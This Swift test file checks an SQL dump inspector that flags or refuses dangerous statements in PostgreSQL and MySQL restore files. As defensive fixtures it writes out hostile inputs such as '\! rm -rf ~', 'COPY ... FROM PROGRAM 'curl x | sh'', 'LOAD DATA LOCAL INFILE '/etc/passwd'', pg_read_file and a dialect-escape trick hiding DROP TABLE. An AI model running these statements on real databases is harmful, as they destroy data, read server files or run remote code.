import DBCore
import DBLanguage
import Foundation
import System
import Testing

private func inspect(_ text: String, _ dialect: SQLDialect? = nil) async throws -> SQLScriptInspection {
    try await inspect(Data(text.utf8), dialect)
}

private func inspect(_ bytes: Data, _ dialect: SQLDialect? = nil) async throws -> SQLScriptInspection {
    let file = try temporaryFile(bytes)
    defer { try? file.close() }
    return try await SQLScriptInspector.inspect(DumpReader(file), dialect: dialect)
}

private let pgDump = #"""
    --
    -- PostgreSQL database dump
    --

    \restrict Qh3b

    -- Dumped from database version 17.5 (Debian 17.5-1.pgdg120+1)
    -- Dumped by pg_dump version 17.10 (Homebrew)

    SET statement_timeout = 0;
    SET client_encoding = 'UTF8';
    SET standard_conforming_strings = on;
    SELECT pg_catalog.set_config('search_path', '', false);
    SET xmloption = content;
    SET default_tablespace = '';

    CREATE EXTENSION IF NOT EXISTS pgcrypto WITH SCHEMA public;
    COMMENT ON EXTENSION pgcrypto IS 'cryptographic functions';
    CREATE TYPE public.mood AS ENUM ('sad', 'ok');
    ALTER TYPE public.mood OWNER TO shop;
    CREATE FUNCTION public.touch() RETURNS trigger LANGUAGE plpgsql AS $$ BEGIN DELETE FROM x; RETURN NEW; END; $$;
    CREATE TABLE public.users (id integer DEFAULT nextval('s'::regclass) NOT NULL, name text, CONSTRAINT c CHECK ((length(name) > 0)));
    ALTER TABLE public.users OWNER TO shop;
    CREATE SEQUENCE public.users_id_seq AS integer START WITH 1;
    CREATE VIEW public."Active Users" AS SELECT id FROM public.users;
    CREATE MATERIALIZED VIEW public.totals AS SELECT count(*) AS count FROM public.users WITH NO DATA;
    COPY public.users (id, name) FROM stdin;
    1	DROP TABLE users;
    \.
    SELECT pg_catalog.setval('public.users_id_seq', 1, true);
    ALTER TABLE ONLY public.users ADD CONSTRAINT users_pkey PRIMARY KEY (id);
    CREATE INDEX users_name ON public.users USING btree (lower(name));
    CREATE TRIGGER touch BEFORE UPDATE ON public.users FOR EACH ROW EXECUTE FUNCTION public.touch();
    GRANT SELECT ON TABLE public.users TO reader;
    REFRESH MATERIALIZED VIEW public.totals;

    --
    -- PostgreSQL database dump complete
    --

    \unrestrict Qh3b

    """#

private let mysqldump = #"""
    -- MySQL dump 10.13  Distrib 8.0.33, for Linux (x86_64)
    --
    -- Host: db.internal    Database: shop
    -- ------------------------------------------------------
    -- Server version	8.0.33-0ubuntu0.22.04.2

    /*!40101 SET @OLD_CHARACTER_SET_CLIENT=@@CHARACTER_SET_CLIENT */;
    /*!50503 SET NAMES utf8mb4 */;
    /*!40103 SET TIME_ZONE='+00:00' */;
    /*!40014 SET @OLD_FOREIGN_KEY_CHECKS=@@FOREIGN_KEY_CHECKS, FOREIGN_KEY_CHECKS=0 */;
    /*!40101 SET @OLD_SQL_MODE=@@SQL_MODE, SQL_MODE='NO_AUTO_VALUE_ON_ZERO' */;
    DROP TABLE IF EXISTS `users`;
    /*!50503 SET character_set_client = utf8mb4 */;
    CREATE TABLE `users` (
      `id` int NOT NULL AUTO_INCREMENT,
      `name` varchar(20) DEFAULT (uuid()),
      PRIMARY KEY (`id`)
    ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;
    LOCK TABLES `users` WRITE;
    /*!40000 ALTER TABLE `users` DISABLE KEYS */;
    INSERT INTO `users` VALUES (1,'it\'s'),(2,NULL),(3,_binary 'x');
    UNLOCK TABLES;
    /*!50001 CREATE VIEW `active` AS SELECT 1 AS `id`*/;
    DELIMITER ;;
    /*!50003 CREATE*/ /*!50017 DEFINER=`root`@`localhost`*/ /*!50003 TRIGGER `t` BEFORE INSERT ON `users` FOR EACH ROW BEGIN
      DELETE FROM x;
    END */;;
    DELIMITER ;
    /*!50001 DROP VIEW IF EXISTS `active`*/;
    /*!50001 CREATE ALGORITHM=UNDEFINED */
    /*!50013 DEFINER=`root`@`localhost` SQL SECURITY DEFINER */
    /*!50001 VIEW `active` AS select `users`.`id` AS `id` from `users` */;
    /*!40101 SET SQL_MODE=@OLD_SQL_MODE */;

    -- Dump completed on 2026-01-01  0:00:00

    """#

@Suite struct SQLScriptInspectorTests {
    @Test func aUsualPgDumpHasNothingToWarnAbout() async throws {
        let inspection = try await inspect(pgDump)
        #expect(inspection.dump == DumpInspection(format: .sql, engine: .postgres, source: "PostgreSQL 17.5",
                                                  objects: ["public.users", "public.Active Users", "public.totals"], canReplace: false))
        #expect(inspection.canRunInTransaction)
        #expect(inspection.refusals.isEmpty)
    }

    @Test func aUsualMysqldumpHasNothingToWarnAbout() async throws {
        let inspection = try await inspect(mysqldump)
        #expect(inspection.dump == DumpInspection(format: .sql, engine: .mysql, source: "MySQL 8.0.33", database: "shop",
                                                  objects: ["users", "active"], isDestructive: true, replacement: "Drops and creates again 1 table."))
        #expect(!inspection.canRunInTransaction)
        #expect(inspection.refusals.isEmpty)
    }

    /// MariaDB runs what is inside of them.
    @Test(arguments: [
        ("BEGIN NOT ATOMIC DROP TABLE a", "BEGIN runs a block of code."), ("ANALYZE DELETE FROM a", "ANALYZE DELETE is not usual in a dump."),
        ("ANALYZE FORMAT=JSON UPDATE a SET b = 1", "ANALYZE FORMAT is not usual in a dump."), ("ANALYZE REPLACE INTO a VALUES (1)", "ANALYZE REPLACE is not usual in a dump."),
    ]) func statementsInsideOfOthersDeleteToo(text: String, warning: String) async throws {
        let inspection = try await inspect(text + ";", .mysql)
        #expect(inspection.dump.isDestructive && inspection.dump.warnings == ["Line 1: \(warning)"])
    }

    /// Forms that the two dumps do not have.
    @Test(arguments: [
        (SQLDialect.postgres, "CREATE UNLOGGED TABLE t (a int);"), (.postgres, "CREATE TABLE p PARTITION OF t FOR VALUES IN ('a');"),
        (.postgres, "SELECT pg_catalog.lo_open('1', 131072); SELECT pg_catalog.lowrite(0, '\\x00'); SELECT pg_catalog.lo_close(0);"),
        (.postgres, "SELECT * FROM pg_catalog.pg_restore_relation_stats('version', '180000'::integer, 'relation', 'public.t'::regclass);"),
        (.postgres, "CREATE TABLE t (a int, b text); INSERT INTO t (a, b) OVERRIDING SYSTEM VALUE VALUES (1, B'01'), (-1, NULL), (DEFAULT, '\\x00') ON CONFLICT DO NOTHING;"),
        (.postgres, "CREATE FUNCTION f() RETURNS int LANGUAGE sql BEGIN ATOMIC SELECT 1; END;"), (.postgres, "ALTER DEFAULT PRIVILEGES FOR ROLE a GRANT SELECT ON TABLES TO b;"),
        (.postgres, "SET NAMES 'UTF8'; CREATE USER MAPPING FOR a SERVER s OPTIONS (password 'x');"), (.postgres, "CREATE POLICY p ON t USING ((a = (SELECT 1)));"),
        (.mysql, "SET @MYSQLDUMP_TEMP_LOG_BIN = @@SESSION.SQL_LOG_BIN;"), (.mysql, "/*!50003 SET sql_mode = 'STRICT_TRANS_TABLES' */ ;"),
        (.mysql, "CREATE TABLE t (a int); INSERT INTO t (a) VALUES (1),(-2) AS new;"), (.mysql, "CREATE SEQUENCE s; SELECT SETVAL(`s`, 5, 0);"),
        (.mysql, "/*!50106 CREATE*/ /*!50117 DEFINER=`a`@`%`*/ /*!50106 EVENT `e` ON SCHEDULE EVERY 1 DAY DO DELETE FROM t */ ;"),
        (.mysql, "ANALYZE TABLE `t` UPDATE HISTOGRAM ON `a` WITH 100 BUCKETS;"), (.mysql, "CREATE TEMPORARY TABLE t (a int);"), (.mysql, "ANALYZE LOCAL TABLE t; BEGIN; BEGIN WORK; COMMIT;"),
        (.mysql, "SET @cs = @@character_set_client, @mode = 'ANSI'; SET character_set_client = utf8mb4; SET sql_mode = @mode; SET character_set_client = @cs, sql_mode = '';"),
    ]) func otherUsualStatements(dialect: SQLDialect, text: String) async throws {
        #expect(try await inspect(text, dialect).dump.warnings.isEmpty)
    }

    // MARK: Refusals (DMP-10)

    @Test func refusesTheCommandsOfTheClient() async throws {
        let postgres = try await inspect(#"""
            -- PostgreSQL database dump
            \! rm -rf ~
            \i other.sql
            \copy t from 'x'
            \connect shop
            \restrict k
            \! ls
            SELECT 1 \gexec
            ;
            -- PostgreSQL database dump complete
            """#)
        #expect(postgres.refusals == [
            "Lines 2 and 7: \\! is a command for psql or mysql, which are not used in a restore.",
            "Line 3: \\i is a command for psql or mysql, which are not used in a restore.",
            "Line 4: \\copy is a command for psql or mysql, which are not used in a restore.",
            "Line 5: \\connect is a command for psql or mysql, which are not used in a restore.",
            "Line 8: \\gexec is a command for psql or mysql, which are not used in a restore.",
        ])
        #expect(postgres.dump.warnings.starts(with: postgres.refusals))

        let mysql = try await inspect("source x.sql\nSYSTEM ls;\n\\. y.sql\n\\! ls\n  delimiter\nSELECT 1\\G\n;\nDELIMITER ;;\nSELECT 1;;\n", .mysql)
        #expect(mysql.refusals.map { $0.prefix { $0 != ":" } } == ["Line 1", "Line 2", "Line 3", "Line 4", "Line 5", "Line 6"])
        #expect(mysql.refusals.map { $0.split(separator: " ")[2] } == ["source", "SYSTEM", "\\.", "\\!", "delimiter", "\\G"])
    }

    @Test(arguments: [
        (SQLDialect.postgres, "COPY t FROM PROGRAM 'curl x | sh';"), (.postgres, "copy \"a b\".t (a, b) /* x */ to\nprogram 'cat';"),
        (.postgres, "COPY (SELECT 1) TO PROGRAM 'cat';"), (.postgres, "COPY BINARY t FROM PROGRAM E'x' WITH (FORMAT csv);"),
        (.mysql, "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t;"), (.mysql, "load data concurrent local infile 'x' into table t;"),
        (.mysql, "/*!50000 LOAD DATA */ /*!50000 LOCAL */ INFILE 'x' INTO TABLE t;"), (.mysql, "LOAD XML LOCAL INFILE 'x' INTO TABLE t;"),
    ]) func refusesProgramsAndLocalFiles(dialect: SQLDialect, text: String) async throws {
        #expect(try await inspect(text, dialect).refusals.count == 1)
        let item = try #require(try ScriptContent(Data(text.utf8), dialect).items.first)
        #expect(item.refusal?.hasPrefix("Line 1: ") == true)
        #expect(item.refusal?.contains("etc") == false)
    }

    @Test(arguments: [
        (SQLDialect.postgres, "COPY program FROM stdin;\n\\.\n"), (.postgres, "INSERT INTO t VALUES ('COPY t FROM PROGRAM ''x''');"),
        (.postgres, "CREATE TABLE program (local text);"), (.mysql, "INSERT INTO t VALUES ('\\'; LOAD DATA LOCAL INFILE');"),
        (.mysql, "LOAD DATA INFILE 'x' INTO TABLE t (local);"), (.mysql, "SELECT 1; -- \\! ls\n# source x\n/* \\! */ SELECT '\\! x';"),
        (.postgres, "SELECT '\\! ls', E'\\'\\! ls', $$\\! ls$$, \"\\!\"; -- \\! ls"),
    ]) func refusesNothingInsideLiterals(dialect: SQLDialect, text: String) async throws {
        #expect(try await inspect(text, dialect).refusals.isEmpty)
    }

    // MARK: What is not usual

    @Test(arguments: [
        ("CREATE ROLE admin SUPERUSER;", "CREATE ROLE admin changes the users of the server."),
        ("CREATE USER mapping;", "CREATE USER mapping changes the users of the server."),
        ("ALTER USER u PASSWORD 's3cret';", "ALTER USER u changes the users of the server."),
        ("GRANT admin TO eve;", "GRANT changes the users of the server."),
        ("DROP OWNED BY u;", "DROP OWNED changes the users of the server."),
        ("SET ROLE postgres;", "SET makes the rest of the file run as another user."),
        ("SET SESSION AUTHORIZATION 'x';", "SET makes the rest of the file run as another user."),
        ("ALTER SYSTEM SET a = 1;", "ALTER SYSTEM changes the settings of the server."),
        ("SET session_replication_role = replica;", "SET session_replication_role is not usual in a dump."),
        ("SET client_encoding = 'LATIN1';", "SET client_encoding says that the text is in LATIN1, but this app reads it as UTF-8."),
        ("SET NAMES 'WIN1252';", "SET client_encoding says that the text is in WIN1252, but this app reads it as UTF-8."),
        ("SELECT evil();", "SELECT evil is not usual in a dump."),
        ("SELECT pg_catalog.setval('a', evil());", "SELECT pg_catalog.setval is not usual in a dump."),
        ("SELECT pg_catalog.setval('a', 1), 2;", "SELECT pg_catalog.setval is not usual in a dump."),
        ("SELECT setval('a', 1);", "SELECT setval is not usual in a dump."),
        ("SELECT pg_catalog.set_config('session_authorization', 'x', false);", "SELECT pg_catalog.set_config changes a setting that is not usual in a dump."),
        ("SELECT secret FROM t WHERE a = 's3cret';", "SELECT is not usual in a dump."),
        ("COPY t FROM '/etc/passwd';", "COPY t reads a file of the server."),
        ("COPY t TO '/tmp/x';", "COPY t writes a file in the server."),
        ("COPY t TO stdout;", "COPY t reads data instead of restoring it."),
        ("DO $$ BEGIN END $$;", "DO runs a block of code."),
        ("DO LANGUAGE plpgsql $$ BEGIN END $$;", "DO runs a block of code."),
        ("DO $$ import os $$ LANGUAGE plpython3u;", "DO runs a block of code in plpython3u, which can do anything on the server."),
        ("CREATE FUNCTION f() RETURNS int AS 'lib.so', 'f' LANGUAGE c;", "CREATE FUNCTION f uses the language c, which can do anything on the server."),
        ("CREATE OR REPLACE FUNCTION f(a int) RETURNS int LANGUAGE 'plperlu' AS '';",
         "CREATE FUNCTION f uses the language plperlu, which can do anything on the server."),
        ("CREATE EXTENSION plpython3u;", "CREATE EXTENSION plpython3u uses the language plpython3u, which can do anything on the server."),
        ("CREATE SUBSCRIPTION s CONNECTION 'host=x password=s3cret' PUBLICATION p;", "CREATE SUBSCRIPTION s connects the server to another one."),
        ("INSERT INTO t VALUES (1, pg_read_file('/x'));", "INSERT INTO t calls the function pg_read_file."),
        ("INSERT INTO t (a) SELECT b FROM u;", "INSERT INTO t saves the result of a query."),
        ("CREATE TABLE t AS SELECT pg_read_file('/x');", "CREATE TABLE t saves the result of a query."),
        ("INSERT INTO t TABLE pg_authid;", "INSERT INTO t saves the result of a query."),
        ("CREATE UNLOGGED TABLE t AS EXECUTE s;", "CREATE TABLE t saves the result of a query."),
        ("UPDATE t SET a = 1;", "UPDATE t changes rows that already exist, which is not usual in a dump."),
        ("MERGE INTO t USING u ON a = b WHEN MATCHED THEN DELETE;", "MERGE changes rows that already exist, which is not usual in a dump."),
        ("INSERT INTO t VALUES (1, 'x') ON CONFLICT (a) DO UPDATE SET b = 's3cret';", "INSERT INTO t changes rows that already exist, which is not usual in a dump."),
        ("LISTEN x;", "LISTEN is not usual in a dump."),
        ("(SELECT 1);", "A statement is not usual in a dump."),
    ]) func warnsAboutPostgresStatements(text: String, warning: String) async throws {
        let inspection = try await inspect("SET lock_timeout = 0;\n" + text, .postgres)
        #expect(inspection.dump.warnings.contains("Line 2: \(warning)"), "\(inspection.dump.warnings)")
        #expect(!inspection.dump.warnings.joined().contains("s3cret"))
        #expect(inspection.refusals.isEmpty)
    }

    @Test(arguments: [
        ("CREATE USER 'eve'@'%' IDENTIFIED BY 's3cret';", "CREATE USER changes the users of the server."),
        ("CREATE DEFINER=table@localhost USER eve;", "CREATE USER eve changes the users of the server."),
        ("GRANT ALL ON *.* TO eve;", "GRANT changes the users of the server."),
        ("SET PASSWORD = 's3cret';", "SET changes the users of the server."),
        ("SET GLOBAL max_connections = 1;", "SET max_connections changes the settings of the server."),
        ("SET @@global.gtid_purged = /*!80000 '+'*/ 'x:1-2';", "SET gtid_purged changes the settings of the server."),
        ("SET @@SESSION.SQL_LOG_BIN= 0;", "SET sql_log_bin hides the restore from the replicas of the server."),
        ("SET sql_mode = CONCAT('ANSI', '_QUOTES');", "SET sql_mode uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET NAMES utf8mb4, GLOBAL max_connections = 1;", "SET max_connections changes the settings of the server."),
        ("SET \(String(repeating: "@a = 1, ", count: 30))GLOBAL max_connections = 1;", "SET has more settings than this app reads."),
        ("USE mysql;", "USE mysql is about a database by its name, which can be another one than the one of the restore."),
        ("CREATE DATABASE /*!32312 IF NOT EXISTS*/ `x` /*!40100 DEFAULT CHARACTER SET utf8mb4 */;",
         "CREATE DATABASE x is about a database by its name, which can be another one than the one of the restore."),
        ("INSERT INTO mysql.user VALUES (1);", "INSERT INTO mysql.user names the database, which can be another one than the one of the restore."),
        ("INSERT INTO t VALUES (1, LOAD_FILE('/x'));", "INSERT INTO t calls the function LOAD_FILE."),
        ("INSERT INTO t VALUES (1, /*!50000 LOAD_FILE*/ ('/x'));", "INSERT INTO t calls the function LOAD_FILE."),
        ("LOAD DATA INFILE '/x' INTO TABLE t;", "LOAD t reads a file of the server."),
        ("SELECT * FROM t INTO OUTFILE '/x';", "SELECT writes a file in the server."),
        ("CREATE FUNCTION f RETURNS STRING SONAME 'x.so';", "CREATE FUNCTION f loads a library into the server."),
        ("CREATE TABLE t SELECT * FROM u;", "CREATE TABLE t saves the result of a query."),
        ("CHANGE MASTER TO MASTER_HOST='x';", "CHANGE changes the server, not only a database."),
        ("START REPLICA;", "START changes the server, not only a database."),
        ("EXECUTE s;", "EXECUTE is not usual in a dump."),
        ("UPDATE t SET a = 1;", "UPDATE t changes rows that already exist, which is not usual in a dump."),
        ("INSERT INTO t VALUES (1, 'x') ON DUPLICATE KEY UPDATE b = 's3cret';", "INSERT INTO t changes rows that already exist, which is not usual in a dump."),
        ("SET character_set_client = 28;", "SET character_set_client uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET sql_mode = 4;", "SET sql_mode uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET sql_mode = 0x414E5349;", "SET sql_mode uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET character_set_client = 'gb\\k';", "SET character_set_client uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET character_set_client = @x;", "SET character_set_client uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET character_set_client = @@character_set_results;", "SET character_set_client uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET @x = CONCAT('g', 'bk'), @y = @x, character_set_client = @y;", "SET character_set_client uses an expression, so this app may not read the rest of the file as the server does."),
        ("SET @m = @@GLOBAL.sql_mode, @@session . sql_mode = @m;", "SET sql_mode uses an expression, so this app may not read the rest of the file as the server does."),
        ("DO SLEEP(9);", "DO is not usual in a dump."),
        ("ALTER ALGORITHM=MERGE DEFINER=`a`@`%` SQL SECURITY INVOKER VIEW other.v AS SELECT 1;", "ALTER VIEW other.v names the database, which can be another one than the one of the restore."),
        ("CREATE JSON RELATIONAL DUALITY VIEW other.v AS SELECT 1;", "CREATE VIEW other.v names the database, which can be another one than the one of the restore."),
        ("ANALYZE SELECT 1;", "ANALYZE SELECT is not usual in a dump."),
    ]) func warnsAboutMySQLStatements(text: String, warning: String) async throws {
        let inspection = try await inspect("SET sql_notes = 0;\n" + text, .mysql)
        #expect(inspection.dump.warnings.contains("Line 2: \(warning)"), "\(inspection.dump.warnings)")
        #expect(!inspection.dump.warnings.joined().contains("s3cret"))
        #expect(inspection.refusals.isEmpty)
    }

    @Test(arguments: [
        (SQLDialect.postgres, "DROP TABLE t;", true), (.postgres, "TRUNCATE t;", true), (.postgres, "DELETE FROM t;", true),
        (.postgres, "ALTER TABLE ONLY public.t DROP CONSTRAINT k;", true),
        (.postgres, "ALTER TABLE t \(String(repeating: "ALTER a SET NOT NULL, ", count: 30))DROP b;", true), (.postgres, "DROP SCHEMA public;", true),
        (.postgres, "CREATE OR REPLACE VIEW v AS SELECT 1;", false), (.postgres, "CREATE TABLE \"DROP\" (a int);", false),
        (.postgres, "CREATE FUNCTION f() RETURNS void LANGUAGE sql AS 'DROP TABLE t';", false),
        (.mysql, "/*!40000 DROP DATABASE IF EXISTS `x`*/;", true), (.mysql, "REPLACE INTO t VALUES (1);", true),
        (.mysql, "CREATE OR REPLACE TABLE t (a int);", true), (.mysql, "INSERT INTO t VALUES ('DROP TABLE t');", false),
        (.postgres, "UPDATE t SET a = 1;", true), (.postgres, "MERGE INTO t USING u ON a = b WHEN MATCHED THEN DO NOTHING;", true),
        (.postgres, "INSERT INTO t VALUES (1) ON CONFLICT (a) DO UPDATE SET a = 2;", true),
        (.postgres, "INSERT INTO t VALUES \(String(repeating: "(1), ", count: 99))(2) ON CONFLICT ON CONSTRAINT k DO UPDATE SET a = 2;", true),
        (.postgres, "INSERT INTO t VALUES (1) ON CONFLICT DO NOTHING;", false), (.postgres, "INSERT INTO update VALUES (1) ON CONFLICT DO NOTHING;", false),
        (.postgres, "INSERT INTO t VALUES ('ON CONFLICT DO UPDATE');", false), (.postgres, "CREATE TRIGGER a BEFORE UPDATE OR DELETE ON t EXECUTE FUNCTION f();", false),
        (.postgres, "WITH a AS (DELETE FROM t RETURNING b) SELECT b FROM a;", true), (.postgres, "WITH a AS (MERGE INTO t USING u ON true WHEN MATCHED THEN DELETE RETURNING 1) SELECT 1;", true),
        (.postgres, "EXPLAIN ANALYZE UPDATE t SET a = 1;", true), (.postgres, "COPY (DELETE FROM t RETURNING *) TO stdout;", true),
        (.postgres, "ALTER TYPE t DROP ATTRIBUTE a;", true), (.mysql, "ALTER TABLE t TRUNCATE PARTITION ALL;", true), (.mysql, "RENAME TABLE t TO u;", true),
        (.postgres, "WITH a AS (SELECT 1) SELECT * FROM a;", false),
        (.mysql, "UPDATE t SET a = 1;", true), (.mysql, "INSERT INTO t VALUES (1),(2) AS new ON DUPLICATE KEY UPDATE a = new.a;", true),
        (.mysql, "INSERT IGNORE INTO t VALUES (1);", false), (.mysql, "INSERT INTO `duplicate` (`update`) VALUES (1);", false),
        (.mysql, "LOAD DATA INFILE 'x' REPLACE INTO TABLE t;", true), (.mysql, "LOAD DATA INFILE 'x' INTO TABLE t (a) SET b = REPLACE(a, 'x', 'y');", false),
    ]) func saysIfItDropsSomething(dialect: SQLDialect, text: String, expected: Bool) async throws {
        #expect(try await inspect(text, dialect).dump.isDestructive == expected)
    }

    @Test(arguments: [
        "BEGIN;", "START TRANSACTION;", "COMMIT;", "END;", "ROLLBACK;", "PREPARE TRANSACTION 'x';", "CREATE DATABASE x;", "DROP DATABASE x;", "VACUUM;",
        "CREATE UNIQUE INDEX CONCURRENTLY i ON t (a);", "DROP INDEX CONCURRENTLY i;", "REINDEX TABLE CONCURRENTLY t;", "ALTER SYSTEM RESET ALL;",
        "ALTER TABLE t DETACH PARTITION p CONCURRENTLY;", "CREATE TABLESPACE s LOCATION '/x';", "DISCARD ALL;",
    ]) func saysWhatCannotRunInATransaction(text: String) async throws {
        let inspection = try await inspect("SET lock_timeout = 0;\n" + text, .postgres)
        #expect(!inspection.canRunInTransaction)
        #expect(inspection.transactionBlockers.first?.hasPrefix("Line 2: \(text.prefix { $0.isLetter })") == true)
        // A restore leaves these out, so they do not keep it from undoing everything.
        let isLeftOut = ["BEGIN;", "START TRANSACTION;", "COMMIT;", "END;"].contains(text)
        #expect(inspection.fitsInOneTransaction == isLeftOut)
        #expect(inspection.dump.warnings.contains { $0.contains("does not work inside a transaction") } == !isLeftOut)
    }

    @Test(arguments: ["SAVEPOINT a;", "ROLLBACK TO SAVEPOINT a;", "REFRESH MATERIALIZED VIEW CONCURRENTLY v;", "CREATE TABLE concurrently_t (a int);", "TRUNCATE t;"])
    func theRestRunsInATransaction(text: String) async throws {
        #expect(try await inspect(text, .postgres).canRunInTransaction)
    }

    // MARK: Origin

    @Test(arguments: [
        ("-- Server version\t10.11.6-MariaDB-log\n", "MariaDB 10.11.6"), ("-- Server version\t5.5.5-10.4.1-MariaDB\n", "MariaDB 10.4.1"),
        ("-- Server version: 8.0.30\n", "MySQL 8.0.30"), ("-- Dumped from database version 18beta1\n", "PostgreSQL 18beta1"), ("-- Server version\n", nil),
    ]) func readsTheVersion(text: String, source: String?) async throws {
        #expect(try await inspect(text, .mysql).dump.source == source)
    }

    @Test(arguments: [
        ("CREATE TABLE `t` (a int) ENGINE=InnoDB;", Engine.mysql), ("/*!40101 SET NAMES utf8 */;", .mysql), ("DELIMITER ;;\nSELECT 1;;\n", .mysql),
        ("CREATE TABLE t (a bigserial);", .postgres), ("SELECT '1'::int;", .postgres), ("CREATE FUNCTION f() RETURNS int LANGUAGE sql AS $$ SELECT 1 $$;", .postgres),
        ("COPY t FROM stdin;\n`a` `b` `c` ENGINE ENGINE\n\\.\n", .postgres), ("-- MariaDB dump 10.19\nSELECT a::int, $$x$$;\n-- Dump completed\n", .mysql),
    ]) func guessesTheEngine(text: String, engine: Engine) async throws {
        #expect(try await inspect(text).dump.engine == engine)
    }

    /// With a guess, a file could hide a statement from the user in what the other dialect reads as a string.
    @Test func readsAFileOfUnknownEngineInBothWays() async throws {
        let inspection = try await inspect(#"INSERT INTO a VALUES ('\'); DROP TABLE t; INSERT INTO b VALUES ('\');"#)
        #expect(inspection.dump.engine == nil)
        #expect(inspection.dump.isDestructive)
        #expect(inspection.dump.objects == ["a", "b"])
        #expect(inspection.dump.warnings.contains("The file does not say whether it is for PostgreSQL, MySQL or SQLite."))
        // Only MySQL can read this one.
        #expect(try await inspect(#"INSERT INTO a VALUES ('it\'s');"#).dump.objects == ["a"])
        #expect(try await inspect("").dump.engine == nil)
        await #expect(throws: DBError.self) { _ = try await inspect("SELECT 'a") }
    }

    @Test func aFileWithoutItsEndMayBeCut() async throws {
        #expect(try await inspect(pgDump.replacing("dump complete", with: "")).dump.warnings.count == 1)
        #expect(try await inspect(mysqldump.replacing("-- Dump completed", with: "--")).dump.warnings.count == 1)
        #expect(try await inspect("SELECT pg_catalog.setval('a', 1, true)", .postgres).dump.warnings == ["Line 1: the last statement does not end. The file may be cut."])
    }

    // MARK: Hostile files

    @Test func severalLinesMakeOneWarning() async throws {
        let text = String(repeating: "UPDATE t SET a = 1;\n", count: 5) + "UPDATE u SET a = 1; UPDATE u SET a = 1;"
        #expect(try await inspect(text, .postgres).dump.warnings == [
            "Lines 1, 2, 3 and 2 more: UPDATE t changes rows that already exist, which is not usual in a dump.",
            "Line 6: UPDATE u changes rows that already exist, which is not usual in a dump.",
        ])
    }

    @Test func manyNamesDoNotHideARefusal() async throws {
        let text = (0..<2_000).map { "CREATE ROLE r\($0);\n" }.joined() + "\\! ls\n"
        let inspection = try await inspect(text, .postgres)
        #expect(inspection.dump.warnings.first == inspection.refusals.first)
        #expect(inspection.refusals.count == 1)
        #expect(inspection.dump.warnings.count == 102)
        #expect(inspection.dump.warnings.last == "There are 1900 more warnings about the users of the server.")
    }

    @Test func namesCannotForgeAWarning() async throws {
        let inspection = try await inspect("CREATE ROLE \"a\nLine 9: ok\u{202E}\";\nCREATE TABLE \"\(String(repeating: "x", count: 5_000))\" (a int);", .postgres)
        #expect(inspection.dump.warnings == ["Line 1: CREATE ROLE a\u{FFFD}Line 9: ok\u{FFFD} changes the users of the server."])
        #expect(inspection.dump.objects.map(\.count) == [128])
    }

    @Test func textMustBeUTF8InPostgresOnly() async throws {
        let bytes = Data("SET lock_timeout = 0;\nINSERT INTO t VALUES (\n'".utf8) + [0xFF, 0x00] .prefix(1) + Data("');\n".utf8)
        await #expect(throws: DBError.file("Line 3 has text that is not UTF-8.")) { _ = try await inspect(bytes, .postgres) }
        #expect(try await inspect(bytes, .mysql).dump.objects == ["t"])
        let copy = Data("CREATE TABLE t (a text);\nCOPY t FROM stdin;\n".utf8) + [0xFF, 0x00, 0x0A] + Data("\\.\n".utf8)
        #expect(try await inspect(copy, .postgres).dump.warnings.isEmpty)
    }

    @Test func canBeCancelled() async throws {
        let file = try temporaryFile(Data("SELECT 1;".utf8))
        defer { try? file.close() }
        let task = Task {
            withUnsafeCurrentTask { $0?.cancel() }
            return try await SQLScriptInspector.inspect(DumpReader(file))
        }
        await #expect(throws: DBError.cancelled) { _ = try await task.value }
    }
}
